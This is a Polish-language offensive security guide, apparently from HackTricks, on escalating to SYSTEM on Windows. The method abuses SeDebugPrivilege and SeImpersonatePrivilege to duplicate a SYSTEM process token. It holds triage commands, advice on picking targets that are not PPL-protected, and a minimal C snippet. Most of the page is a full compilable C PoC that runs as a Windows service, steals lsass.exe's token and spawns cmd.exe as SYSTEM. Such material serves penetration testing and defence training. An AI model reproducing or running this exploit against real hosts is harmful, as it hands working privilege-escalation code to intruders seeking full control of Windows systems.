# <span class="translation-source-anchor" id="sedebug--seimpersonate---copy-token"></span>SeDebug + SeImpersonate — kopiowanie tokenu

{{#include ../../banners/hacktricks-training.md}}

Ta strona opisuje wariant **ręcznej kradzieży tokenu** , w którym kontekst **wysokiego poziomu integralności** , mający już uprawnienia **`SeDebugPrivilege`** i **`SeImpersonatePrivilege`** , otwiera odpowiedni proces **SYSTEM** , **duplikuje jego token** i **uruchamia nowy proces** z tym tokenem.

Jeśli potrzebujesz tylko szybko uzyskać powłokę `SYSTEM` z uprzywilejowanego procesu administratora, sprawdź też:

{{#ref}}
seimpersonate-from-high-to-system.md
{{#endref}}

Jeśli **nie** masz dostępu przez uchwyt procesu, ale masz **`SeImpersonatePrivilege`**, metoda **named pipe / Potato** jest zwykle łatwiejsza:

{{#ref}}
named-pipe-client-impersonation.md
{{#endref}}

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

## <span class="translation-source-anchor" id="quick-triage"></span>Szybka weryfikacja

Przed wypróbowaniem metody kopiowania tokenu sprawdź, czy bieżący proces działa już w odpowiednim kontekście:

```cmd
whoami /groups | findstr /i "high mandatory"
whoami /priv | findstr /i "SeDebugPrivilege SeImpersonatePrivilege"
```

Notes:

- To **`SeDebugPrivilege`** pozwala otwierać wiele **niechronionych** procesów SYSTEM, nawet gdy ich lista DACL normalnie by na to nie pozwalała.
- To **`SeImpersonatePrivilege`** sprawia, że późniejsze użycie **`CreateProcessWithTokenW`** jest praktyczne.
- Jeśli metoda kopiowania tokenu daje tylko słaby lub filtrowany token SYSTEM, ukradnij token z **innego procesu SYSTEM**.

## <span class="translation-source-anchor" id="pick-the-target-process-carefully"></span>Starannie wybierz proces docelowy

Tę technikę zwykle demonstruje się na procesie **`lsass.exe`**, ale we współczesnym systemie Windows jest to często **niewłaściwy cel**:

- Jeśli włączona jest funkcja **LSA Protection / RunAsPPL** , proces **`lsass.exe`** jest chroniony i zwykły proces administratora z uprawnieniem `SeDebugPrivilege` nadal nie będzie mógł go otworzyć.<sup>[[2]](#references)</sup>
- Wybieraj **niechronione procesy SYSTEM, które nie działają jako PPL** , takie jak **`winlogon.exe`**, **`wininit.exe`**, **`services.exe`** lub wczesną instancję **`svchost.exe`** .
- **Procesy chronione** i niektóre procesy specjalne, takie jak **`System`** lub **`csrss.exe`** , nie są realistycznymi celami dla tej techniki w trybie użytkownika.
- Uruchomiony z podwyższonymi uprawnieniami program **Process Hacker / Process Explorer** pozwoli sprawdzić, czy token procesu docelowego rzeczywiście ma potrzebne uprawnienia, zanim go zduplikujesz.

## <span class="translation-source-anchor" id="api-details-that-matter-in-practice"></span>Szczegóły API istotne w praktyce

Wiele publicznych PoC żąda uprawnień **`PROCESS_ALL_ACCESS`** i **`TOKEN_ALL_ACCESS`**, ale powoduje to więcej szumu, niż jest to konieczne. W praktyce:

- Otwórz proces docelowy tylko z wymaganymi uprawnieniami (zwykle **`PROCESS_QUERY_INFORMATION`** lub **`PROCESS_QUERY_LIMITED_INFORMATION`**).
- Otwórz token z uprawnieniami potrzebnymi do tworzenia procesu: **`TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY`**.
- Użyj **`DuplicateTokenEx(..., TokenPrimary, ...)`** , aby utworzyć **token główny**; sam token personifikacji nie wystarczy do utworzenia nowego procesu.
- Jeśli **`CreateProcessWithTokenW`** zwraca błąd **`1314`**, przełącz się na **`CreateProcessAsUserW`**.
- Jeśli uruchamiasz proces z poziomu **usługi / sesji 0**, pamiętaj, że **`CreateProcessWithTokenW`** pozostawia proces potomny w **sesji procesu wywołującego**. Jeśli potrzebujesz widocznej powłoki pulpitu, użyj **`CreateProcessAsUserW`** i przenieś token do żądanej sesji.<sup>[[1]](#references)</sup>

Minimalny, nowoczesny przebieg wygląda tak:

```c
HANDLE hp = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
HANDLE hTok = NULL, hDup = NULL;
OpenProcessToken(hp, TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY, &hTok);
DuplicateTokenEx(hTok, MAXIMUM_ALLOWED, NULL,
                 SecurityImpersonation, TokenPrimary, &hDup);
CreateProcessWithTokenW(hDup, LOGON_WITH_PROFILE,
                        L"C:\\Windows\\System32\\cmd.exe",
                        NULL, 0, NULL, NULL, &si, &pi);
```

## <span class="translation-source-anchor" id="full-service-poc"></span>Pełny PoC jako usługa

Poniższy kod **wykorzystuje uprawnienia `SeDebugPrivilege` i `SeImpersonatePrivilege`** , aby skopiować token z **procesu działającego jako SYSTEM** i mającego **wszystkie uprawnienia tokenu**. W tym przypadku kod można skompilować i użyć jako **pliku binarnego usługi systemu Windows** , aby sprawdzić, czy ta metoda działa.<sup>[[3]](#references)</sup>

Główna część **kodu, w której następuje podniesienie uprawnień** , znajduje się w funkcji **`Exploit`** . W tej funkcji widać, że wyszukiwany jest **`lsass.exe`** , następnie **kopiowany jest jego token**, a na koniec token ten służy do uruchomienia nowego **`cmd.exe`** ze wszystkimi uprawnieniami skopiowanego tokenu.

Na nowoczesnych hostach często warto zastąpić **`lsass.exe`** innym **procesem SYSTEM niechronionym przez PPL** , na przykład **`winlogon.exe`**, **`wininit.exe`** lub **`services.exe`**.

Inne procesy działające jako SYSTEM, które mają wszystkie lub większość uprawnień tokenu, to: **`services.exe`**, **`svchost.exe`** (niektóre z pierwszych), **`wininit.exe`**, **`csrss.exe`**... Pamiętaj, że zazwyczaj **nie będzie można skopiować tokenu z chronionego procesu**.

```c
// From https://cboard.cprogramming.com/windows-programming/106768-running-my-program-service.html
#include <windows.h>
#include <tlhelp32.h>
#include <tchar.h>
#pragma comment (lib, "advapi32")

TCHAR* serviceName = TEXT("TokenDanceSrv");
SERVICE_STATUS serviceStatus;
SERVICE_STATUS_HANDLE serviceStatusHandle = 0;
HANDLE stopServiceEvent = 0;

//This function will find the pid of a process by name
int FindTarget(const char *procname) {

	HANDLE hProcSnap;
	PROCESSENTRY32 pe32;
	int pid = 0;

	hProcSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
	if (INVALID_HANDLE_VALUE == hProcSnap) return 0;

	pe32.dwSize = sizeof(PROCESSENTRY32);

	if (!Process32First(hProcSnap, &pe32)) {
			CloseHandle(hProcSnap);
			return 0;
	}

	while (Process32Next(hProcSnap, &pe32)) {
			if (lstrcmpiA(procname, pe32.szExeFile) == 0) {
					pid = pe32.th32ProcessID;
					break;
			}
		}

	CloseHandle(hProcSnap);

	return pid;
}


int Exploit(void) {

    HANDLE hSystemToken, hSystemProcess;
	HANDLE dupSystemToken = NULL;
    HANDLE hProcess, hThread;
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
	int pid = 0;


    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    ZeroMemory(&pi, sizeof(pi));

	// open high privileged process
	if ( pid = FindTarget("lsass.exe") )
		hSystemProcess = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
	else
		return -1;

	// extract high privileged token
    if (!OpenProcessToken(hSystemProcess, TOKEN_ALL_ACCESS, &hSystemToken)) {
        CloseHandle(hSystemProcess);
        return -1;
    }

	// make a copy of a token
	DuplicateTokenEx(hSystemToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &dupSystemToken);

	// and spawn a new process with higher privs
    CreateProcessAsUserA(dupSystemToken, "C:\\windows\\system32\\cmd.exe",
						NULL, NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi);

    return 0;
}


void WINAPI ServiceControlHandler( DWORD controlCode ) {
	switch ( controlCode ) {
		case SERVICE_CONTROL_SHUTDOWN:
		case SERVICE_CONTROL_STOP:
			serviceStatus.dwCurrentState = SERVICE_STOP_PENDING;
			SetServiceStatus( serviceStatusHandle, &serviceStatus );

			SetEvent( stopServiceEvent );
			return;

		case SERVICE_CONTROL_PAUSE:
			break;

		case SERVICE_CONTROL_CONTINUE:
			break;

		case SERVICE_CONTROL_INTERROGATE:
			break;

		default:
			break;
	}
	SetServiceStatus( serviceStatusHandle, &serviceStatus );
}

void WINAPI ServiceMain( DWORD argc, TCHAR* argv[] ) {
	// initialise service status
	serviceStatus.dwServiceType = SERVICE_WIN32;
	serviceStatus.dwCurrentState = SERVICE_STOPPED;
	serviceStatus.dwControlsAccepted = 0;
	serviceStatus.dwWin32ExitCode = NO_ERROR;
	serviceStatus.dwServiceSpecificExitCode = NO_ERROR;
	serviceStatus.dwCheckPoint = 0;
	serviceStatus.dwWaitHint = 0;

	serviceStatusHandle = RegisterServiceCtrlHandler( serviceName, ServiceControlHandler );

	if ( serviceStatusHandle ) {
		// service is starting
		serviceStatus.dwCurrentState = SERVICE_START_PENDING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		// do initialisation here
		stopServiceEvent = CreateEvent( 0, FALSE, FALSE, 0 );

		// running
		serviceStatus.dwControlsAccepted |= (SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN);
		serviceStatus.dwCurrentState = SERVICE_RUNNING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		Exploit();
		WaitForSingleObject( stopServiceEvent, -1 );

		// service was stopped
		serviceStatus.dwCurrentState = SERVICE_STOP_PENDING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		// do cleanup here
		CloseHandle( stopServiceEvent );
		stopServiceEvent = 0;

		// service is now stopped
		serviceStatus.dwControlsAccepted &= ~(SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN);
		serviceStatus.dwCurrentState = SERVICE_STOPPED;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );
	}
}


void InstallService() {
	SC_HANDLE serviceControlManager = OpenSCManager( 0, 0, SC_MANAGER_CREATE_SERVICE );

	if ( serviceControlManager ) {
		TCHAR path[ _MAX_PATH + 1 ];
		if ( GetModuleFileName( 0, path, sizeof(path)/sizeof(path[0]) ) > 0 ) {
			SC_HANDLE service = CreateService( serviceControlManager,
							serviceName, serviceName,
							SERVICE_ALL_ACCESS, SERVICE_WIN32_OWN_PROCESS,
							SERVICE_AUTO_START, SERVICE_ERROR_IGNORE, path,
							0, 0, 0, 0, 0 );
			if ( service )
				CloseServiceHandle( service );
		}
		CloseServiceHandle( serviceControlManager );
	}
}

void UninstallService() {
	SC_HANDLE serviceControlManager = OpenSCManager( 0, 0, SC_MANAGER_CONNECT );

	if ( serviceControlManager ) {
		SC_HANDLE service = OpenService( serviceControlManager,
			serviceName, SERVICE_QUERY_STATUS | DELETE );
		if ( service ) {
			SERVICE_STATUS serviceStatus;
			if ( QueryServiceStatus( service, &serviceStatus ) ) {
				if ( serviceStatus.dwCurrentState == SERVICE_STOPPED )
					DeleteService( service );
			}
			CloseServiceHandle( service );
		}
		CloseServiceHandle( serviceControlManager );
	}
}

int _tmain( int argc, TCHAR* argv[] )
{
	if ( argc > 1 && lstrcmpi( argv[1], TEXT("install") ) == 0 ) {
		InstallService();
	}
	else if ( argc > 1 && lstrcmpi( argv[1], TEXT("uninstall") ) == 0 ) {
		UninstallService();
	}
	else  {
		SERVICE_TABLE_ENTRY serviceTable[] = {
			{ serviceName, ServiceMain },
			{ 0, 0 }
		};

		StartServiceCtrlDispatcher( serviceTable );
	}

	return 0;
}
```

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Funkcja CreateProcessWithTokenW (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw)
- [2] [Konfigurowanie dodatkowej ochrony LSA (Microsoft Learn)](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/configuring-additional-lsa-protection)
- [3] [Uruchamianie mojego programu jako usługi (cboard.cprogramming.com) – szkielet usługi systemu Windows użyty w PoC](https://cboard.cprogramming.com/windows-programming/106768-running-my-program-service.html)

{{#include ../../banners/hacktricks-training.md}}
